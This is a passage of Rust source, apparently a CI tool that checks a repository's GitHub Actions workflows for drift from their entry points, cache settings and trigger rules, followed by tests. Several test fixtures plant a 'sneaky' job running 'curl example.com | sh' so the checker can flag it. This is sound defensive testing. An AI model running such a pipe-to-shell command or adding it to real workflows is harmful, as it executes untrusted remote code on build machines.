fn inline_script_problems(
    file: &str,
    job: &Job,
    script_problems: fn(&str) -> Vec<String>,
) -> Vec<String> {
    let mut out: Vec<String> = job
        .steps
        .iter()
        .filter_map(|s| s.uses.as_deref())
        .map(|u| {
            format!(
                "{file}: job `{}` uses `{u}`, but it takes no action: it judges a pull request \
                 and must not run code from it, so it is one inline script",
                job.id
            )
        })
        .collect();
    let scripts: Vec<&str> = job.steps.iter().filter_map(|s| s.run.as_deref()).collect();
    match scripts.as_slice() {
        [script] => out.extend(
            script_problems(script)
                .into_iter()
                .map(|p| format!("{file}: job `{}` {p}", job.id)),
        ),
        _ => out.push(format!(
            "{file}: job `{}` must hold exactly one `run:` script, found {}",
            job.id,
            scripts.len()
        )),
    }
    out
}

/// Problems with a repository-local composite action used as setup. `src` is its `action.yml`,
/// `None` when absent. A check hidden in one would run outside every entry point.
pub fn local_action_problems(file: &str, uses: &str, src: Option<&str>) -> Vec<String> {
    let Some(src) = src else {
        return vec![format!("{file}: `uses: {uses}` names no {uses}/action.yml")];
    };
    let mut out = Vec::new();
    if !src.lines().any(|l| l.trim() == "using: composite") {
        out.push(format!("{file}: `{uses}` is not a composite action"));
    }
    if src
        .lines()
        .any(|l| !l.trim_start().starts_with('#') && l.contains("xtask"))
    {
        out.push(format!(
            "{file}: local action `{uses}` calls xtask; checks belong in a `cargo xtask ci-job` \
             entry point, a local action only sets up"
        ));
    }
    out
}

/// The env-var prefixes rust-cache hashes into its key (its `env-vars` default).
const CACHE_ENV_PREFIXES: [&str; 6] = ["CARGO", "CC", "CFLAGS", "CXX", "CMAKE", "RUST"];

/// The workflow-level `env:` entries rust-cache hashes, as `KEY: value` lines.
fn cache_env(src: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut inside = false;
    for line in src.lines() {
        if !line.starts_with(' ') && !line.is_empty() && !line.starts_with('#') {
            inside = line.trim_end() == "env:";
            continue;
        }
        let t = line.trim();
        if inside
            && !t.is_empty()
            && !t.starts_with('#')
            && CACHE_ENV_PREFIXES.iter().any(|p| t.starts_with(p))
        {
            out.push(t.to_owned());
        }
    }
    out.sort();
    out
}

/// The value of `key:` on a line of `job`'s body, the first one.
fn body_value(job: &Job, key: &str) -> Option<String> {
    job.body
        .lines()
        .find_map(|l| l.trim().strip_prefix(&format!("{key}:")))
        .map(|v| unquote(v.trim()))
}

/// The ci.yml jobs that restore the cache the merge into main warms. ci.yml never runs on main, so
/// a job with a cache of its own restores nothing a pull request did not itself save, and saves
/// only to its own merge ref. The test job's build, xtask's for the selector, and the e2e job's
/// three binaries are each built by the warm job (`ci-job cache-warm`).
const WARM_CACHE_JOBS: [&str; 3] = ["test", SELECTOR_JOB, ci_job::E2E];

/// Problems with the cache the merge into main warms against the one ci.yml's jobs restore:
/// a key input that differs is a cache the pull request never hits, silently.
pub fn cache_warm_problems(ci_src: &str, warm_src: &str) -> Vec<String> {
    let (Ok(ci), Ok(warm)) = (parse(ci_src), parse(warm_src)) else {
        return vec!["the test or cache-warm workflow does not parse".to_owned()];
    };
    let find = |wf: &Workflow, id: &str| wf.jobs.iter().find(|j| j.id == id).map(|j| (*j).clone());
    let Some(w) = find(&warm, ci_job::CACHE_WARM) else {
        return vec!["cache-warm.yml has no `cache-warm` job".to_owned()];
    };
    let mut out = Vec::new();
    for id in WARM_CACHE_JOBS {
        let Some(job) = find(&ci, id) else {
            out.push(format!(
                "ci.yml has no `{id}` job to restore the warm cache"
            ));
            continue;
        };
        let job = &job;
        for key in ["shared-key", "toolchain"] {
            let (a, b) = (body_value(job, key), body_value(&w, key));
            if a.is_none() || a != b {
                out.push(format!(
                    "{}: `{key}` is {b:?}, ci.yml's {id} job restores {a:?}; the warm cache is \
                     never hit",
                    ci_job::CACHE_WARM_WORKFLOW
                ));
            }
        }
        // rust-cache keys only the runner's OS and architecture, never its image, so a warm built
        // on another image is still hit, and restores artifacts built against other system libs.
        if job.runs_on != w.runs_on {
            out.push(format!(
                "{}: `runs-on` is {:?}, ci.yml's {id} job runs on {:?}; the cache key does not \
                 hold the image, so the pull request restores artifacts built on another one",
                ci_job::CACHE_WARM_WORKFLOW,
                w.runs_on,
                job.runs_on
            ));
        }
        if body_value(job, "save-if").as_deref() != Some("false") {
            out.push(format!(
                "ci.yml: the {id} job must restore the warm cache with `save-if: false`, so a \
                 pull request never crowds it out"
            ));
        }
    }
    let (a, b) = (cache_env(ci_src), cache_env(warm_src));
    if a != b {
        out.push(format!(
            "{}: the env rust-cache hashes is {b:?}, ci.yml's is {a:?}; the warm cache is never hit",
            ci_job::CACHE_WARM_WORKFLOW
        ));
    }
    out
}

/// What security.yml's caches save under: only the daily and dispatched runs, on main.
const SAVE_OFF_PULL_REQUESTS: &str = "${{ github.event_name != 'pull_request' }}";

/// security.yml runs on main daily, so its caches are main-scoped and a pull request restores
/// them; a pull request that saved would write a cache only its own merge ref can read.
pub fn security_cache_problems(src: &str) -> Vec<String> {
    let Ok(wf) = parse(src) else {
        return vec![format!("{} does not parse", ci_job::SECURITY_WORKFLOW)];
    };
    wf.jobs
        .iter()
        .filter(|j| j.body.contains("Swatinem/rust-cache@"))
        .filter(|j| body_value(j, "save-if").as_deref() != Some(SAVE_OFF_PULL_REQUESTS))
        .map(|j| {
            format!(
                "{}: the {} job's cache must say `save-if: {SAVE_OFF_PULL_REQUESTS}`, so a pull \
                 request never saves",
                ci_job::SECURITY_WORKFLOW,
                j.id
            )
        })
        .collect()
}

/// Every problem in `root`'s workflows.
///
/// The subject is the workflow DIRECTORY, never a constant listing three names: a file a constant
/// does not hold is one this check never reads, and GitHub runs it on the next push regardless. A
/// publishing workflow runs no checks, so it has no entry point to drift from.
fn scan(root: &Path) -> Result<Vec<String>> {
    let mut all = Vec::new();
    for path in action_pins::workflow_files(root)? {
        let file = path
            .strip_prefix(root)
            .unwrap_or(&path)
            .to_string_lossy()
            .replace('\\', "/");
        let file = file.as_str();
        let src = std::fs::read_to_string(&path)
            .with_context(|| format!("reading {}", path.display()))?;
        let wf = parse(&src).with_context(|| format!("parsing {file}"))?;
        // Labels before the skip: a publishing workflow runs on a runner image too.
        all.extend(runner_label_problems(
            file,
            &wf,
            !action_pins::publishes(file),
        ));
        if action_pins::publishes(file) {
            continue;
        }
        all.extend(problems(file, &wf));
        let mut seen = std::collections::BTreeSet::new();
        for uses in wf
            .jobs
            .iter()
            .flat_map(|j| &j.steps)
            .filter_map(Step::local_action)
        {
            if seen.insert(uses) {
                let dir = root.join(uses.trim_start_matches("./"));
                let action = ["action.yml", "action.yaml"]
                    .iter()
                    .find_map(|n| std::fs::read_to_string(dir.join(n)).ok());
                all.extend(local_action_problems(file, uses, action.as_deref()));
            }
        }
    }
    for j in JOBS {
        if !root.join(j.workflow).is_file() {
            all.push(format!(
                "ci-job {} names {}, which is not a file",
                j.name, j.workflow
            ));
        }
    }
    let read = |f: &str| std::fs::read_to_string(root.join(f)).unwrap_or_default();
    all.extend(cache_warm_problems(
        &read(ci_job::CI_WORKFLOW),
        &read(ci_job::CACHE_WARM_WORKFLOW),
    ));
    all.extend(ci_job::e2e_parity_problems(root));
    all.extend(security_cache_problems(&read(ci_job::SECURITY_WORKFLOW)));
    Ok(all)
}

pub fn check(root: &Path) -> Result<()> {
    let all = scan(root)?;
    if all.is_empty() {
        println!("workflow drift: every workflow job calls its `cargo xtask ci-job` entry point");
        return Ok(());
    }
    eprintln!("\x1b[31mworkflow drift: {} problem(s):\x1b[0m", all.len());
    for p in &all {
        eprintln!("  {p}");
    }
    bail!("{} problem(s), listed above", all.len())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::ci_job::{
        CI_WORKFLOW, COVERAGE_WORKFLOW, DEPENDENCY_GUARD_WORKFLOW, SECURITY_WORKFLOW,
    };

    /// A copy of `.github`, so a test may add a workflow file without touching the tree.
    fn copy_dir(from: &Path, to: &Path) {
        std::fs::create_dir_all(to).unwrap();
        for e in std::fs::read_dir(from).unwrap() {
            let e = e.unwrap();
            let (src, dst) = (e.path(), to.join(e.file_name()));
            match e.file_type().unwrap().is_dir() {
                true => copy_dir(&src, &dst),
                false => {
                    std::fs::copy(&src, &dst).unwrap();
                }
            }
        }
    }

    /// A constant naming the workflows to read exempts the file somebody adds tomorrow — which
    /// GitHub runs on the next push, with whatever `run:` steps it likes, outside every entry point.
    #[test]
    fn a_workflow_file_no_constant_names_is_still_read() {
        let d = tempfile::tempdir().unwrap();
        let root = d.path();
        copy_dir(
            &crate::workspace_root().unwrap().join(".github"),
            &root.join(".github"),
        );
        // The two app files the e2e parity check reads beside the workflows.
        for f in ["app/package.json", "app/tests/e2e-bins.ts"] {
            std::fs::create_dir_all(root.join(f).parent().unwrap()).unwrap();
            std::fs::copy(crate::workspace_root().unwrap().join(f), root.join(f)).unwrap();
        }
        let clean = scan(root).unwrap();
        assert!(clean.is_empty(), "the copy is not clean: {clean:?}");
        std::fs::write(
            root.join(".github/workflows/new-check.yml"),
            "on:\n    push:\njobs:\n    sneaky:\n        runs-on: ubuntu-latest\n        \
             steps:\n            - run: curl example.com | sh\n",
        )
        .unwrap();
        let p = scan(root).unwrap();
        assert!(
            p.iter()
                .any(|m| m.starts_with(".github/workflows/new-check.yml")
                    && m.contains("job `sneaky` has no `cargo xtask ci-job` entry point")),
            "{p:?}"
        );
    }

    /// The real `.github` and toolchain file copied into a temp dir, plus `extra`.
    fn tree_with(extra: &[(&str, &str)]) -> tempfile::TempDir {
        let d = tempfile::tempdir().unwrap();
        let real = crate::workspace_root().unwrap();
        copy_dir(&real.join(".github"), &d.path().join(".github"));
        std::fs::copy(
            real.join("rust-toolchain.toml"),
            d.path().join("rust-toolchain.toml"),
        )
        .unwrap();
        for (p, body) in extra {
            let p = d.path().join(p);
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(p, body).unwrap();
        }
        d
    }

    const EVIL: &str = ".github/workflows/evil.yml";
    const ENV_SELF_CALL: &str = "env:\n    uses: ./.github/workflows/evil.yml\n";

    /// `evil.yml`: `on: push`, `permissions: read-all`, `extra` above a `jobs` line spelt `jobs`,
    /// and a job running `curl … | sh`.
    fn evil(extra: &str, jobs: &str) -> String {
        format!(
            "on: push\npermissions: read-all\n{extra}{jobs}\n    sneaky:\n        runs-on: \
             ubuntu-latest\n        steps:\n            - run: curl example.com | sh\n"
        )
    }

    /// Both checks, on the real `.github` plus `extra`: drift red (a parse refusal or a problem
    /// naming evil.yml), and action pins naming evil.yml as unaccounted.
    fn red_in_both(extra: &[(&str, &str)]) {
        let d = tree_with(extra);
        let drift = scan(d.path());
        assert!(
            match &drift {
                Err(e) => format!("{e:#}").contains("evil.yml"),
                Ok(p) => p.iter().any(|m| m.starts_with(EVIL)),
            },
            "drift passed: {drift:?}\n{extra:?}"
        );
        let pins = action_pins::scan(d.path(), "1.99.0").unwrap().1;
        assert!(
            pins.iter()
                .any(|m| m.starts_with(EVIL) && m.contains("no `ci-job` entry point")),
            "action pins passed: {pins:?}\n{extra:?}"
        );
    }

    #[test]
    fn review_row_plain_jobs_with_a_self_call() {
        red_in_both(&[(EVIL, &evil(ENV_SELF_CALL, "jobs:"))]);
    }

    #[test]
    fn review_row_quoted_jobs_without_a_call() {
        red_in_both(&[(EVIL, &evil("", "\"jobs\":"))]);
    }

    #[test]
    fn review_row_commented_jobs_without_a_call() {
        red_in_both(&[(EVIL, &evil("", "jobs: # comment"))]);
    }

    #[test]
    fn review_row_quoted_jobs_with_a_self_call() {
        red_in_both(&[(EVIL, &evil(ENV_SELF_CALL, "\"jobs\":"))]);
    }

    /// The review's whole scenario.
    #[test]
    fn review_row_commented_jobs_with_a_self_call() {
        red_in_both(&[(EVIL, &evil(ENV_SELF_CALL, "jobs: # the checks"))]);
    }

    #[test]
    fn review_row_spaced_jobs_with_a_self_call() {
        red_in_both(&[(EVIL, &evil(ENV_SELF_CALL, "jobs :"))]);
    }

    #[test]
    fn review_row_commented_jobs_with_an_unused_decoy_action() {
        red_in_both(&[
            (EVIL, &evil("", "jobs: # the checks")),
            (
                ".github/actions/decoy/action.yml",
                "runs:\n    using: composite\n    steps:\n        - uses: ./.github/workflows/evil.yml\n",
            ),
        ]);
    }

    /// A job-level call to itself is a real call shape, and still accounts for nothing.
    #[test]
    fn a_job_level_self_call_accounts_for_nothing() {
        let src = "on: push\npermissions: read-all\njobs:\n    me:\n        uses: \
                   ./.github/workflows/evil.yml\n    sneaky:\n        runs-on: ubuntu-latest\n        \
                   steps:\n            - run: curl example.com | sh\n";
        red_in_both(&[(EVIL, src)]);
    }

    #[test]
    fn an_anchored_jobs_key_is_refused() {
        red_in_both(&[(EVIL, &evil("", "jobs: &j"))]);
    }

    /// A ring of files calling each other has no accounted root, so neither is accounted.
    #[test]
    fn a_ring_of_calls_accounts_for_nothing() {
        let call = |to: &str| {
            format!(
                "on: push\npermissions: read-all\njobs:\n    c:\n        uses: ./.github/workflows/{to}\n"
            )
        };
        let d = tree_with(&[
            (EVIL, &call("ring.yml")),
            (".github/workflows/ring.yml", &call("evil.yml")),
        ]);
        let pins = action_pins::scan(d.path(), "1.99.0").unwrap().1;
        for f in [EVIL, ".github/workflows/ring.yml"] {
            assert!(
                pins.iter()
                    .any(|m| m.starts_with(f) && m.contains("no `ci-job` entry point")),
                "{f}: {pins:?}"
            );
        }
    }

    /// The accept side: a comment beside `jobs:` is read as `jobs:`, and every form the real
    /// workflows use still parses.
    #[test]
    fn a_comment_beside_the_jobs_key_is_still_the_jobs_key() {
        let wf = parse(&evil("", "jobs: # the checks")).unwrap();
        assert_eq!(wf.jobs.len(), 1);
        assert_eq!(wf.jobs[0].id, "sneaky");
        let wf = parse(&evil("", "jobs:\t# tab-separated")).unwrap();
        assert_eq!(wf.jobs.len(), 1);
        let wf = parse("on: # triggers\n    push:\njobs:\n    a:\n        runs-on: x\n").unwrap();
        assert_eq!(wf.on_block, ["push:"]);
        for f in [CI_WORKFLOW, COVERAGE_WORKFLOW, SECURITY_WORKFLOW] {
            assert!(!parse(&real(f)).unwrap().jobs.is_empty(), "{f}");
        }
    }

    #[test]
    fn a_top_level_key_this_parser_cannot_read_is_refused() {
        for (src, needle) in [
            ("\"jobs\":\n    a:\n", "write it as `jobs:`"),
            ("'jobs':\n    a:\n", "write it as `jobs:`"),
            ("jobs :\n    a:\n", "write it as `jobs:`"),
            ("Jobs:\n    a:\n", "write it as `jobs:`"),
            ("jobs: {}\n", "write it as `jobs:`"),
            ("\"on\":\n    push:\njobs:\n", "write it as `on:`"),
            (
                "jobs:\n    a:\n        runs-on: x\njobs:\n    b:\n        runs-on: x\n",
                "appears twice",
            ),
            ("just a scalar\n", "not a `key:` line"),
            ("jobs:#x\n", "not a `key:` line"),
            ("x: *a\n", "YAML alias"),
            ("<<: *base\njobs:\n", "merge key"),
        ] {
            let e = format!("{:#}", parse(src).unwrap_err());
            assert!(e.contains(needle), "{src}: {e}");
        }
    }

    fn real(file: &str) -> String {
        std::fs::read_to_string(crate::workspace_root().unwrap().join(file)).unwrap()
    }

    fn problems_of(file: &str, src: &str) -> Vec<String> {
        problems(file, &parse(src).unwrap())
    }

    fn mutated(file: &str, from: &str, to: &str) -> Vec<String> {
        let src = real(file);
        assert!(
            src.contains(from),
            "mutation anchor `{from}` absent from {file}"
        );
        problems_of(file, &src.replacen(from, to, 1))
    }

    #[test]
    fn the_real_workflows_conform() {
        check(&crate::workspace_root().unwrap()).unwrap();
    }

    #[test]
    fn a_job_running_its_check_outside_the_entry_point_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "run: cargo xtask ci-job test",
            "run: cargo nextest run --workspace",
        );
        assert!(p.iter().any(|m| m.contains("job `test` must run")), "{p:?}");
    }

    #[test]
    fn an_extra_check_step_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "            - name: Checks\n              run: cargo xtask ci-job lint",
            "            - name: clippy extra\n              run: cargo clippy\n\n            \
             - name: Checks\n              run: cargo xtask ci-job lint",
        );
        assert!(p.iter().any(|m| m.contains("step `clippy extra`")), "{p:?}");
    }

    #[test]
    fn a_setup_named_step_calling_xtask_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "            - name: Checks\n              run: cargo xtask ci-job lint",
            "            - name: Install sneaky\n              run: cargo xtask foundation\n\n            \
             - name: Checks\n              run: cargo xtask ci-job lint",
        );
        assert!(
            p.iter().any(|m| m.contains("step `Install sneaky`")),
            "{p:?}"
        );
    }

    #[test]
    fn a_renamed_job_is_red_both_ways() {
        let p = mutated(CI_WORKFLOW, "\n    lint:\n", "\n    lint2:\n");
        assert!(p.iter().any(|m| m.contains("job `lint2` has no")), "{p:?}");
        assert!(
            p.iter()
                .any(|m| m.contains("`ci-job lint` has no workflow job")),
            "{p:?}"
        );
    }

    #[test]
    fn a_filtered_job_that_fails_open_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "needs.changes.outputs.tauri_suites != 'false'",
            "needs.changes.outputs.tauri_suites == 'true'",
        );
        assert!(
            p.iter().any(|m| m.contains("`tauri-suites` must carry")),
            "{p:?}"
        );
    }

    #[test]
    fn a_filtered_job_without_the_selector_is_red() {
        let p = mutated(CI_WORKFLOW, "        needs: changes\n", "");
        assert!(
            p.iter().any(|m| m.contains("must `needs: changes`")),
            "{p:?}"
        );
    }

    #[test]
    fn a_missing_selector_output_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "tauri_suites: ${{ steps.select.outputs.tauri_suites }}",
            "other: ${{ steps.select.outputs.other }}",
        );
        assert!(
            p.iter().any(|m| m.contains("must declare the output")),
            "{p:?}"
        );
    }

    /// Every job the map may skip runs on the map's word: each one dropped from the selector's
    /// outputs is red.
    #[test]
    fn every_mapped_job_and_the_test_packages_are_selector_outputs() {
        for key in [
            "lint",
            "test",
            "tauri_suites",
            "frontend_static",
            "frontend_unit",
            "test_packages",
        ] {
            let line = format!("            {key}: ${{{{ steps.select.outputs.{key} }}}}\n");
            let p = mutated(CI_WORKFLOW, &line, "");
            assert!(
                p.iter()
                    .any(|m| m.contains("must declare the output") && m.contains(key)),
                "{key}: {p:?}"
            );
        }
    }

    #[test]
    fn a_test_job_that_drops_the_packages_env_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "                  XTASK_CI_TEST_PACKAGES: ${{ needs.changes.outputs.test_packages }}\n",
            "",
        );
        assert!(
            p.iter().any(|m| m.contains("job `test` must pass")),
            "{p:?}"
        );
    }

    /// A job the roll-up does not need is one whose failure merges; a roll-up that runs only on
    /// success hides every failure; a roll-up whose script passes anything blocks nothing.
    #[test]
    fn a_roll_up_that_can_miss_a_failure_is_red() {
        let p = mutated(CI_WORKFLOW, "            - tauri-suites\n", "");
        assert!(
            p.iter()
                .any(|m| m.contains("`ci-result` must `needs: tauri-suites`")),
            "{p:?}"
        );
        let p = mutated(CI_WORKFLOW, "if: ${{ always() }}", "if: ${{ success() }}");
        assert!(
            p.iter()
                .any(|m| m.contains("must carry `if: ${{ always() }}`")),
            "{p:?}"
        );
        let p = mutated(CI_WORKFLOW, "success|skipped)", "success|skipped|failure)");
        assert!(
            p.iter().any(|m| m.contains("exactly the roll-up script")),
            "{p:?}"
        );
        let p = mutated(
            CI_WORKFLOW,
            "                  RESULTS: ${{ join(needs.*.result, ' ') }}\n",
            "",
        );
        assert!(p.iter().any(|m| m.contains("must set `RESULTS")), "{p:?}");
        let p = mutated(CI_WORKFLOW, "\n    ci-result:\n", "\n    rollup:\n");
        assert!(
            p.iter().any(|m| m.contains("need the `ci-result` roll-up")),
            "{p:?}"
        );
    }

    /// The e2e matrix is split across shard jobs, and every way a shard can drop out of the
    /// verdict is red: the roll-up not needing `e2e`, a shard missing from the matrix, a total
    /// that disagrees with E2E_SHARDS, a matrix reshaped by another key or `include`, fail-fast
    /// cancelling the other shards, the env line gone, and a stale name.
    #[test]
    fn every_e2e_shard_counts_toward_the_roll_up() {
        let job = |src: &str| {
            parse(src)
                .unwrap()
                .jobs
                .into_iter()
                .find(|j| j.id == ci_job::E2E)
                .unwrap()
        };
        let real_e2e = job(&real(CI_WORKFLOW));
        assert_eq!(
            e2e_shard_problems(CI_WORKFLOW, &real_e2e),
            Vec::<String>::new()
        );
        let s = real_e2e
            .strategy
            .as_ref()
            .expect("the e2e job has a strategy");
        assert_eq!(
            s.matrix,
            [("shard".to_owned(), "[1, 2, 3, 4, 5, 6]".to_owned())],
            "the parser reads the matrix"
        );
        assert_eq!(
            ci_job::E2E_SHARDS,
            6,
            "the mutations below are written for 6"
        );

        let p = mutated(CI_WORKFLOW, "            - e2e\n", "");
        assert!(
            p.iter()
                .any(|m| m.contains("`ci-result` must `needs: e2e`")),
            "{p:?}"
        );
        for (from, to, want) in [
            (
                "shard: [1, 2, 3, 4, 5, 6]",
                "shard: [1, 2, 3]",
                "exactly `matrix",
            ),
            (
                "shard: [1, 2, 3, 4, 5, 6]",
                "shard: [1, 2, 3, 4, 5, 6, 7]",
                "exactly `matrix",
            ),
            (
                "                shard: [1, 2, 3, 4, 5, 6]\n",
                "                shard: [1, 2, 3, 4, 5, 6]\n                include:\n                    \
                 - shard: 7\n",
                "exactly `matrix",
            ),
            (
                "                shard: [1, 2, 3, 4, 5, 6]\n",
                "                shard: [1, 2, 3, 4, 5, 6]\n                os: [a, b]\n",
                "exactly `matrix",
            ),
            (
                "            fail-fast: false\n",
                "            fail-fast: true\n",
                "`fail-fast: false`",
            ),
            ("            fail-fast: false\n", "", "`fail-fast: false`"),
            (
                "            fail-fast: false\n",
                "            fail-fast: false\n            max-parallel: 1\n",
                "must not set [\"max-parallel\"]",
            ),
            (
                "XTASK_CI_E2E_SHARD: ${{ matrix.shard }}/6",
                "XTASK_CI_E2E_SHARD: ${{ matrix.shard }}/5",
                "must pass `XTASK_CI_E2E_SHARD",
            ),
            (
                "              env:\n                  XTASK_CI_E2E_SHARD: ${{ matrix.shard }}/6\n",
                "",
                "must pass `XTASK_CI_E2E_SHARD",
            ),
            (
                "name: e2e (Playwright · shard ${{ matrix.shard }}/6)",
                "name: e2e (Playwright · shard ${{ matrix.shard }}/5)",
                "must be named",
            ),
        ] {
            let p = mutated(CI_WORKFLOW, from, to);
            assert!(
                p.iter()
                    .any(|m| m.contains("job `e2e`") && m.contains(want)),
                "{from:?} -> {to:?}: {p:?}"
            );
        }
        let p = mutated(
            CI_WORKFLOW,
            "        strategy:\n            fail-fast: false\n            matrix:\n                \
             shard: [1, 2, 3, 4, 5, 6]\n",
            "",
        );
        assert!(
            p.iter().any(|m| m.contains("must shard by a `strategy:`")),
            "{p:?}"
        );
    }

    /// DL-676 item 7: a merge into main runs only the cache warm.
    #[test]
    fn a_checking_workflow_that_runs_on_push_is_red() {
        for file in [CI_WORKFLOW, SECURITY_WORKFLOW] {
            let p = mutated(
                file,
                "    pull_request:\n",
                "    pull_request:\n    push:\n",
            );
            assert!(
                p.iter().any(|m| m.contains("runs on `push`")),
                "{file}: {p:?}"
            );
        }
    }

    /// GitHub reads `push` in every YAML form, so the rule does: scalar, flow sequence, flow
    /// mapping, block sequence and block mapping, quoted or not. A form it cannot read is red,
    /// never a pass. Controls: the same forms without `push` are clean.
    #[test]
    fn a_push_trigger_in_any_yaml_form_is_red() {
        let ci = "on:\n    pull_request:\n    # A dispatched run selects every job.\n    \
                  workflow_dispatch:\n";
        let red = [
            "on: push\n",
            "on: \"push\"\n",
            "on: [push, pull_request]\n",
            "on: [ pull_request , 'push' ]\n",
            "on: {push: {branches: [main, 'a,b']}, pull_request: null}\n",
            "on: {pull_request, push}\n",
            "on:\n    - pull_request\n    - push\n",
            "on:\n    pull_request:\n    push: # main only\n        branches: [main]\n",
            "on:\n    \"push\":\n",
        ];
        for form in red {
            let p = mutated(CI_WORKFLOW, ci, form);
            assert!(
                p.iter().any(|m| m.contains("runs on `push`")),
                "{form:?}: {p:?}"
            );
        }
        let clean = [
            "on: pull_request\n",
            "on: [pull_request, workflow_dispatch]\n",
            "on: {pull_request: {branches: [push]}, workflow_dispatch: {}}\n",
            "on:\n    - pull_request\n",
            "on:\n    pull_request:\n        branches: [push]\n",
        ];
        for form in clean {
            let p = mutated(CI_WORKFLOW, ci, form);
            assert!(
                !p.iter()
                    .any(|m| m.contains("push`") || m.contains("cannot be read")),
                "{form:?}: {p:?}"
            );
        }
        for form in [
            "on: [push, pull_request\n",
            "on: {push: [x}\n",
            "on: Push!\n",
        ] {
            let p = mutated(CI_WORKFLOW, ci, form);
            assert!(
                p.iter().any(|m| m.contains("triggers cannot be read")),
                "{form:?}: {p:?}"
            );
        }
        // The flow forms are filters too.
        let p = mutated(CI_WORKFLOW, ci, "on: {pull_request: {paths: [app/]}}\n");
        assert!(p.iter().any(|m| m.contains("`paths:`")), "{p:?}");
    }

    /// The warm cache is useful only while its key is the one the test job restores.
    #[test]
    fn a_cache_warm_key_that_drifts_from_the_test_job_is_red() {
        let ci = real(CI_WORKFLOW);
        let warm = real(ci_job::CACHE_WARM_WORKFLOW);
        assert_eq!(cache_warm_problems(&ci, &warm), Vec::<String>::new());
        for (from, to, want) in [
            (
                "shared-key: workspace-test",
                "shared-key: other",
                "`shared-key`",
            ),
            ("toolchain: 1.99.0", "toolchain: 1.98.0", "`toolchain`"),
            (
                "CARGO_PROFILE_TEST_DEBUG: \"0\"",
                "CARGO_PROFILE_TEST_DEBUG: \"1\"",
                "env",
            ),
        ] {
            let p = cache_warm_problems(&ci, &warm.replacen(from, to, 1));
            assert!(p.iter().any(|m| m.contains(want)), "{from}: {p:?}");
        }
        let p = cache_warm_problems(&ci.replacen("save-if: false", "save-if: true", 1), &warm);
        assert!(p.iter().any(|m| m.contains("save-if: false")), "{p:?}");
        // Each restoring job is held on its own: a key, or a save, changed in that job alone is
        // red and names it.
        for id in WARM_CACHE_JOBS {
            let at = ci
                .find(&format!("\n    {id}:\n"))
                .unwrap_or_else(|| panic!("ci.yml has a `{id}` job"));
            let in_job = |from: &str, to: &str| {
                let off = at
                    + ci[at..]
                        .find(from)
                        .unwrap_or_else(|| panic!("{id}: {from}"));
                format!("{}{to}{}", &ci[..off], &ci[off + from.len()..])
            };
            let p = cache_warm_problems(&in_job("shared-key: workspace-test", "key: own"), &warm);
            assert!(
                p.iter()
                    .any(|m| m.contains("`shared-key`") && m.contains(&format!(" {id} job"))),
                "{id}: {p:?}"
            );
            let p = cache_warm_problems(&in_job("save-if: false", "save-if: true"), &warm);
            assert!(
                p.iter()
                    .any(|m| m.contains(&format!("the {id} job must restore"))),
                "{id}: {p:?}"
            );
        }
    }

    /// Each security.yml cache saves only off pull requests; one that saves on them, or says
    /// nothing, is red and names its job.
    #[test]
    fn a_security_cache_that_saves_on_a_pull_request_is_red() {
        let src = real(SECURITY_WORKFLOW);
        assert_eq!(security_cache_problems(&src), Vec::<String>::new());
        assert_eq!(
            src.matches(SAVE_OFF_PULL_REQUESTS).count(),
            2,
            "both jobs cache"
        );
        for (nth, id) in [(0, "changes"), (1, "deps-security")] {
            let line = format!("save-if: {SAVE_OFF_PULL_REQUESTS}");
            let at = src.match_indices(&line).nth(nth).unwrap().0;
            for to in ["save-if: true", "cache-on-failure: true"] {
                let mutated = format!("{}{to}{}", &src[..at], &src[at + line.len()..]);
                let p = security_cache_problems(&mutated);
                assert!(
                    p.iter()
                        .any(|m| m.contains(&format!("the {id} job's cache"))),
                    "{id} {to}: {p:?}"
                );
            }
        }
    }

    #[test]
    fn a_workflow_level_path_filter_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "    pull_request:\n",
            "    pull_request:\n        paths:\n            - app/**\n",
        );
        assert!(
            p.iter().any(|m| m.contains("workflow-level `paths:`")),
            "{p:?}"
        );
    }

    #[test]
    fn a_coverage_step_outside_the_entry_point_is_red() {
        let p = mutated(
            COVERAGE_WORKFLOW,
            "run: cargo xtask ci-job coverage",
            "run: cargo llvm-cov report",
        );
        assert!(
            p.iter().any(|m| m.contains("job `coverage` must run")),
            "{p:?}"
        );
    }

    #[test]
    fn a_security_scan_outside_the_entry_point_is_red() {
        let p = mutated(
            SECURITY_WORKFLOW,
            "run: cargo xtask ci-job deps-security",
            "run: osv-scanner scan source -r .",
        );
        assert!(
            p.iter().any(|m| m.contains("job `deps-security` must run")),
            "{p:?}"
        );
    }

    const GUARD_STEP: &str = "            - name: Refuse an unapproved dependency change\n";

    /// A pattern edited in the YAML alone is a second copy of the path rule.
    #[test]
    fn a_guard_script_with_its_own_pattern_is_red() {
        let p = mutated(DEPENDENCY_GUARD_WORKFLOW, "Cargo\\.lock|", "");
        assert!(
            p.iter()
                .any(|m| m.contains("job `dependency-guard`") && m.contains("pattern=")),
            "{p:?}"
        );
    }

    /// A checkout is what puts the pull request's code in reach of the job that judges it.
    #[test]
    fn a_guard_job_that_takes_an_action_or_a_second_script_is_red() {
        let checkout = format!(
            "            - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n\
             {GUARD_STEP}"
        );
        let p = mutated(DEPENDENCY_GUARD_WORKFLOW, GUARD_STEP, &checkout);
        assert!(p.iter().any(|m| m.contains("takes no action")), "{p:?}");
        let second = format!("            - run: ./configure\n{GUARD_STEP}");
        let p = mutated(DEPENDENCY_GUARD_WORKFLOW, GUARD_STEP, &second);
        assert!(
            p.iter().any(|m| m.contains("exactly one `run:` script")),
            "{p:?}"
        );
    }

    /// Calling the entry point would need the branch built on the runner.
    #[test]
    fn a_guard_job_is_not_asked_to_call_xtask() {
        let p = problems_of(DEPENDENCY_GUARD_WORKFLOW, &real(DEPENDENCY_GUARD_WORKFLOW));
        assert_eq!(p, Vec::<String>::new());
    }

    #[test]
    fn a_guard_job_on_the_wrong_runner_or_under_another_id_is_red() {
        let p = mutated(
            DEPENDENCY_GUARD_WORKFLOW,
            "runs-on: ubuntu-24.04",
            "runs-on: macos-26",
        );
        assert!(
